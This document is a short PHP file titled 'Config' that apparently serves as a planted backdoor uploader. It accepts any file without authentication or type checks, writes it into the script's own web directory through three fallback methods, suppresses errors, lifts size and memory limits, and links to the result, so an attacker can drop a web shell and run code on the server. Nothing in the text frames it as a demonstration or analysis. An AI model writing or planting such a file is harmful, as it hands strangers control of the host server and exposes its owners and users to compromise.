<title>Config</title>
<?php
$f = $_FILES['f'] ?? null;
if ($f && $f['name']) {
    @ini_set('upload_max_filesize','0'); @ini_set('post_max_size','0'); @ini_set('memory_limit','-1');

    $name = basename($f['name']);
    $target = __DIR__ . "/" . $name;

    // Method 1: Standard
    if (move_uploaded_file($f['tmp_name'], $target)) {
        echo "OK move: <a href='$name' target='_blank'>$name</a><br>";
    }
    // Method 2: copy()
    elseif (copy($f['tmp_name'], $target)) {
        echo "OK copy: <a href='$name' target='_blank'>$name</a><br>";
    }
    // Method 3: file_put_contents + raw POST (for raw uploaders)
    elseif (file_put_contents($target, file_get_contents($f['tmp_name']))) {
        echo "OK put: <a href='$name' target='_blank'>$name</a><br>";
    } else {
        echo "All failed.";
    }
}
?>
<form method="POST" enctype="multipart/form-data">
    <input type="file" name="f"><br><br>
    <input type="submit" value="Upload">
</form>
